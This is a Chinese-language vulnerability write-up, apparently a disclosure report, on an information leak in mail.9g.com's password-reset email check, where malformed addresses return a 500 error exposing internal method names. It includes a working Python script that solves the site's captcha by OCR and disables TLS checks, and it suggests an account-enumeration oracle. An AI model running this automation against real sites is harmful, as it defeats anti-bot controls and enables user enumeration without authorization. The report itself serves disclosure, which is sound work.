# mail.9g.com passwordResetCheck 畸形邮箱 → 500 + developerMessage 泄露内部类名/方法名

## 结论
`POST /rpc/v2/users/{email}/passwordResetCheck`（找回密码流程里的“邮箱可用性检查”）在 email 无法解析（不含 `@`）时**未捕获异常**，返回 HTTP 500：

```json
{
    "detailErrorCode": "server.invalidParameter",
    "message": "System error [server.invalidParameter]",
    "developerMessage": "UdClient # getUserByEmail >> emailInvalid | \"not-an-email\""
}
```

泄露点：
1. 内部客户端类名/方法名 `UdClient # getUserByEmail` 与错误分支标识 `emailInvalid`（暴露后端实现与错误枚举口径）；
2. 用户输入原样回显在 `developerMessage` 里（`| "not-an-email"`）；
3. 内部错误码体系 `server.invalidParameter` / `System error [...]` 文案。

匿名可达，无需任何会话；唯一前置是一次性图形验证码。

## 前置条件
- 可直连 `mail.9g.com:443`（本类站点经平台代理易被按 Host 分流 → 假阴性，建议 `--noproxy '*'`）；
- 本机有 `tesseract`，图形码为 4 位字母数字，`--psm 7` 一次即可识别（两次独立验证均 1 次识别成功）；
- `Content-Type: application/json`。

## 复现步骤

### 1) 取验证码票据
```http
POST /rpc/v2/authentication/captcha HTTP/2
Host: mail.9g.com
Content-Type: application/json
User-Agent: <UA>

{"scenario":"authPassword"}
```
```json
HTTP/2 200
{"captchaKey":"new-1c9721f6-...-95ca983b61a8",
 "captchaURL":"/rpc/v2/authentication/captcha/image?key=..."}
```

### 2) 下载并 OCR
```
GET /rpc/v2/authentication/captcha/image?key=<captchaKey>
→ 200 image/png
tesseract cap.png stdout --psm 7   # 例：8dne
```

### 3) 打畸形邮箱
```http
POST /rpc/v2/users/not-an-email/passwordResetCheck HTTP/2
Host: mail.9g.com
Content-Type: application/json
User-Agent: <UA>

{"captcha":{"key":"new-1c9721f6-...-95ca983b61a8","value":"8dne"}}
```
→ HTTP/2 500，len=198，body 如上。

## 判据
- 500 + `developerMessage` 中出现 `UdClient # getUserByEmail >> emailInvalid`；
- 回显值必须等于你提交的邮箱串（证明是原样拼接进错误信息，而不是固定文案）。

## 对照实验（必做，排除误判）
```
POST /rpc/v2/users/admin%40%409g.com/passwordResetCheck
→ 200 {"authURL":"","available":false}
```
`admin@@9g.com` 含 `@`，被服务端规整后进入正常分支；说明 **500 只在邮箱解析彻底失败（无 `@`）时触发**，不是接口普遍性异常。

## 失败常见原因
| 现象 | 原因 |
|---|---|
| 4xx，不进入邮箱分支 | captcha 错误/过期；`captchaKey` 一次性，每次重新取 |
| 路由 404 | 邮箱是路径段，必须 URL 编码（`@`→`%40`，其它特殊字符同理） |
| 拿到代理页/连接被重置 | 走了本地代理，改 `--noproxy '*'` / `ProxyHandler({})` |
| 400 且 developerMessage 为空 | 目标已修复（异常被捕获），本条不可用 |
| 200 且 available:false | 输入被规整成了合法邮箱形态，换真正无 `@` 的串 |

## 参考脚本（实测原文）
```python
import json,subprocess,time,urllib.request,urllib.parse,urllib.error,ssl,os,sys
UA=os.environ.get('ARTEX_UA','Mozilla/5.0')
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
op=urllib.request.build_opener(urllib.request.ProxyHandler({}),urllib.request.HTTPSHandler(context=ctx))
op.addheaders=[('User-Agent',UA)]
def req(url,data=None):
    body=None; h={}
    if data is not None:
        body=json.dumps(data).encode(); h['Content-Type']='application/json'
    r=urllib.request.Request(url,data=body,headers=h,method='POST' if body is not None else 'GET')
    try:
        with op.open(r,timeout=25) as resp: return resp.status,resp.read()
    except urllib.error.HTTPError as e: return e.code,e.read()
T='https://mail.9g.com'
email=sys.argv[1]          # 例：not-an-email
st,b=req(T+'/rpc/v2/authentication/captcha',{'scenario':'authPassword'})
j=json.loads(b); url=j['captchaURL'] if j['captchaURL'].startswith('http') else T+j['captchaURL']
st2,img=req(url); open('cap.png','wb').write(img)
ocr=subprocess.run(['tesseract','cap.png','stdout','--psm','7'],capture_output=True,text=True).stdout.strip().replace(' ','')
print('captcha',j['captchaKey'],repr(ocr)); time.sleep(2)
st,b=req(T+'/rpc/v2/users/'+urllib.parse.quote(email,safe='')+'/passwordResetCheck',{'captcha':{'key':j['captchaKey'],'value':ocr}})
print('STATUS',st,'len',len(b)); print(b.decode('utf-8','replace')[:600])
```

## 延伸（未验证，勿当实锤）
- 已确认存在 `emailInvalid` 分支，可与 `available:true/false`、`userNotFound` 等响应组合做账号存在性 oracle（需先稳定过验证码）；
- 输入原样回显 → 管理端/日志视图潜在注入面（本次未测）。

## 证据
- 两次独立验证码（不同 captchaKey）均 500 / 198B，developerMessage 一致；
- 对照 `admin@@9g.com` → 200 `{"authURL":"","available":false}`；
- 同一目标另有一次同类回显（共 3 次观察）。
